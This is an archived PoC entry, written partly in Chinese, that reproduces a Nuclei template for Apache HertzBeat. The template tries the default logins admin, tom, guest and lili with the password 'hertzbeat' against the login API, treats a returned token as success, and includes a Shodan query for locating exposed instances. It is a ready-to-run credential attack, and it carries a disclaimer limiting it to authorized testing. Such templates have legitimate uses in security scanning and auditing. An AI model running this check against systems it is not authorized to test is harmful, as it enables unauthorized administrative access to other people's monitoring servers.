---
title: 'apache-hertzbeat-default-login: Apache HertzBeat - Default Credentials'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache HertzBeat
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/apache-hertzbeat-default-login.yaml
biupoc_url: https://poc.biu.life/ti/hVTA9FreWyRJNhVxCNCAbgpM8jgIPLGfiAjoWlY7WO8VOyTFXcvxgcQVGKdGGn9Z5W25M_EohMXERF3OEwOeqeOC5ukHlFpVLHuWRuhGkPQEbO8
references:
- https://docs.escape.tech/documentation/reference/vulnerabilities/apache_hertzbeat_default_login/
- https://hertzbeat.apache.org/docs/start/account-modify/
- https://github.com/projectdiscovery/nuclei-templates/issues/10638
- https://s4e.io/tools/apache-hertzbeat-default-login-scanner
- https://hub.docker.com/r/apache/hertzbeat
- https://hertzbeat.apache.org/docs/start/quickstart/
- https://hertzbeat.apache.org/docs/
- https://github.com/apache/hertzbeat
---

# apache-hertzbeat-default-login: Apache HertzBeat - Default Credentials

> 数据来源：[BiuPoC](https://poc.biu.life/ti/hVTA9FreWyRJNhVxCNCAbgpM8jgIPLGfiAjoWlY7WO8VOyTFXcvxgcQVGKdGGn9Z5W25M_EohMXERF3OEwOeqeOC5ukHlFpVLHuWRuhGkPQEbO8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache HertzBeat
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Apache HertzBeat enables default admin (and others) credentials. An attacker can execute unauthorized operations.

## PoC

```yaml
id: apache-hertzbeat-default-login

info:
  name: Apache HertzBeat - Default Credentials
  author: securitytaters,icarot
  severity: high
  description: |
    Apache HertzBeat enables default admin (and others) credentials. An attacker can execute unauthorized operations.
  reference:
    - https://github.com/apache/hertzbeat
  metadata:
    max-request: 4
    verified: true
    shodan-query: title:"HertzBeat"
  tags: apache,hertzbeat,default-login,vuln

variables:
  password: hertzbeat

http:
  - raw:
      - |
        POST /api/account/auth/form HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"type":0,"identifier":"{{username}}","credential":"{{password}}"}

    attack: pitchfork
    payloads:
      username:
        - admin
        - tom
        - guest
        - lili

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"token":'
          - '{"data":{'
          - 'role":'
        condition: and

      - type: word
        part: content_type
        words:
          - 'application/json'

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100f6c2ac46d9f094cc709a5c178d8919ea652026a9624cfcf326e6a175e32889b70220138a4cd4f234b5cc6ef47cb953ab485ce6828de0682ab55ced3762796298fb76:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_apache-hertzbeat-default-login-apache-hertzbeat-default-credentials.yaml`](../../pocs/2025/2025_apache-hertzbeat-default-login-apache-hertzbeat-default-credentials.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/apache-hertzbeat-default-login.yaml
- https://docs.escape.tech/documentation/reference/vulnerabilities/apache_hertzbeat_default_login/
- https://hertzbeat.apache.org/docs/start/account-modify/
- https://github.com/projectdiscovery/nuclei-templates/issues/10638
- https://s4e.io/tools/apache-hertzbeat-default-login-scanner
- https://hub.docker.com/r/apache/hertzbeat
- https://hertzbeat.apache.org/docs/start/quickstart/
- https://hertzbeat.apache.org/docs/
- https://github.com/apache/hertzbeat
